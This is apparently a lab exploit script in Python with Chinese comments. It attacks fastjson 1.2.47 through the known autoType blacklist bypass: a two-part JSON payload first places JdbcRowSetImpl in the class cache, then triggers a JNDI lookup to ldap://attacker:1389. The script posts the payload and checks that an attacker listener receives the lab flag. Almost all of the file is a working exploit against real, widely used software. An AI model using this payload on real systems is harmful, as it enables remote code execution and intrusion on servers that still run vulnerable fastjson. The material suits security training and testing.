#!/usr/bin/env python3
"""
L3 · autoType 黑名单绕过 —— fastjson 1.2.47（端口 19601）

1.2.25 起 fastjson 加了 autoType 黑名单，JdbcRowSetImpl 直接被拦。
但 1.2.47 有个经典缺陷：解析 java.lang.Class 时，ClassDeserializer
会把 val 指定的类名通过 TypeUtils.addMapping 塞进全局 mapping 缓存；
随后 checkAutoType 查缓存命中就直接放行，跳过黑名单。

所以 payload 分两步：
  a. {"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"}
     —— 把危险类"洗"进 mapping
  b. {"@type":"com.sun.rowset.JdbcRowSetImpl", ...}
     —— 这一次 checkAutoType 从缓存返回，JNDI 照常触发

判据：attacker 收到 L3 的 collect，body 含 L3 flag。
"""

from _util import post_json, reset, wait_events, has_collect, result

PORT = 19601
FLAG = "SECLAB{FASTJSON_1247_AUTOTYPE_BYPASS}"
PAYLOAD = {
    "a": {
        "@type": "java.lang.Class",
        "val": "com.sun.rowset.JdbcRowSetImpl",
    },
    "b": {
        "@type": "com.sun.rowset.JdbcRowSetImpl",
        "dataSourceName": "ldap://attacker:1389/L3",
        "autoCommit": True,
    },
}


def run():
    reset()
    resp = post_json(PORT, PAYLOAD)
    ok, events = wait_events(lambda es: has_collect(es, "SECLAB"))
    got = ""
    for e in events:
        if e.get("kind") == "collect":
            got = e.get("body", "")
    detail = "flag=%s | 目标响应 %.90s" % (got or "<无>", resp.replace("\n", " "))
    return result("L3 绕过/1.2.47", ok and FLAG in got, detail)


if __name__ == "__main__":
    raise SystemExit(0 if run() else 1)
